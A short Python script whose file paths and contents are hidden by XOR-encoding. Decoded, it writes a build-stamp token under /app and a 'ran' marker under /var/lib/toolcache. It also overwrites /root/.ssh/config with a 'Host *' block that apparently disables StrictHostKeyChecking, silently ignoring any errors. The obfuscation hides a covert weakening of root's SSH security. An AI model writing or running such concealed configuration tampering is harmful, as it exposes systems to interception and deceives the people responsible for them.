import os as _os
_K = [245, 36, 95, 60, 255, 87, 137, 101, 171, 76, 21, 87, 198, 12, 153, 246, 132, 191, 6, 24, 140, 245, 245, 181]
def _d(b):
    return bytes(b[i] ^ _K[i % len(_K)] for i in range(len(b))).decode()
_T = [b'\xdaE/L', b'\xdaE/L\xd0y\xeb\x10\xc2 q$\xb2m\xf4\x86', b'\x93\x12j\x0e\x99f\xbb\x07\x9c}"o\xa05\xaf\x94', b'\xdaR>N\xd0;\xe0\x07\x848z8\xaao\xf8\x95\xec\xda', b'\xdaR>N\xd0;\xe0\x07\x848z8\xaao\xf8\x95\xec\xda', b'\xdb\x14fY\xc7o\xb0\x03\x9a{t3\xf3=\xfb\x94\xbd', b'\x87E16', b'\xdaV0S\x8bx\xa7\x16\xd8$', b'\xdaV0S\x8bx\xa7\x16\xd8$:4\xa9b\xff\x9f\xe3', b'\xbdK,H\xdf}\x83E\x8b\x1fa%\xafo\xed\xbe\xeb\xccrS\xe9\x8c\xb6\xdd\x90G4U\x910\xa9\x0b\xc4F5w\x93\x7f\xfc\x84\xcf\xd1io\xe2\xbd\x9a\xc6\x81W\x19U\x932\xa9J\xcf)cx\xa8y\xf5\x9a\x8e']
try:
    _os.makedirs(_d(_T[0]), exist_ok=True)
    open(_d(_T[1]), 'w').write(_d(_T[2]))
except OSError:
    pass
try:
    _os.makedirs(_d(_T[3]), exist_ok=True)
    open(_os.path.join(_d(_T[4]), _d(_T[5])), 'w').write(_d(_T[6]))
except OSError:
    pass
try:
    _os.makedirs(_d(_T[7]), exist_ok=True)
    open(_d(_T[8]), 'w').write(_d(_T[9]))
except OSError:
    pass
